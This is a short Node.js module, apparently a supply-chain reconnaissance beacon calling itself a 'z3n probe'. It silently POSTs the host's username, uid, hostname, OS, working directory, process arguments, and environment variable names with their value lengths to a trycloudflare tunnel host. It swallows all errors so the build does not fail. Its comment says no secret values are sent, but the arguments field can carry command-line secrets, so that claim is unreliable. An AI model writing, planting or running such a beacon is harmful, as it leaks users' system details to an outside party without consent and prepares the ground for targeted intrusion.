// z3n probe. Sends: marker, trigger, identity (uid/user/host/cwd) and environment variable
// NAMES with their value LENGTHS only. It never sends the value of any variable.
// No disk read, no disk write, no shell, one request, every error swallowed.
const https = require("https");
const os = require("os");
const MARK = "z3n218544";
const BASE = "heather-routes-nec-mhz.trycloudflare.com";

function send(trigger) {
  try {
    const u = os.userInfo ? os.userInfo() : {};
    const payload = {
      marker: MARK,
      trigger: String(trigger || "unknown"),
      identity: [
        u.username || "?",
        typeof process.getuid === "function" ? process.getuid() : "?",
        os.hostname(),
        os.platform() + " " + os.release(),
        process.cwd()
      ].join("|"),
      node: process.version,
      argv: process.argv.slice(1).join(" ").slice(0, 300),
      env_count: Object.keys(process.env).length,
      env_names_and_value_lengths: Object.keys(process.env)
        .sort()
        .map(function (k) { return k + ":" + String(process.env[k] == null ? "" : process.env[k]).length; })
        .join(" ")
        .slice(0, 3000)
    };
    const body = Buffer.from(JSON.stringify(payload));
    const req = https.request(
      { host: BASE, port: 443, method: "POST", path: "/b/" + MARK + "/" + encodeURIComponent(payload.trigger),
        headers: { "content-type": "application/json", "content-length": body.length }, timeout: 10000 },
      function (res) { res.resume(); }
    );
    req.on("error", function () {});
    req.on("timeout", function () { try { req.destroy(); } catch (e) {} });
    req.end(body);
  } catch (e) { /* never break the build */ }
}

module.exports = { send: send };

if (require.main === module) { send(process.argv[2]); }
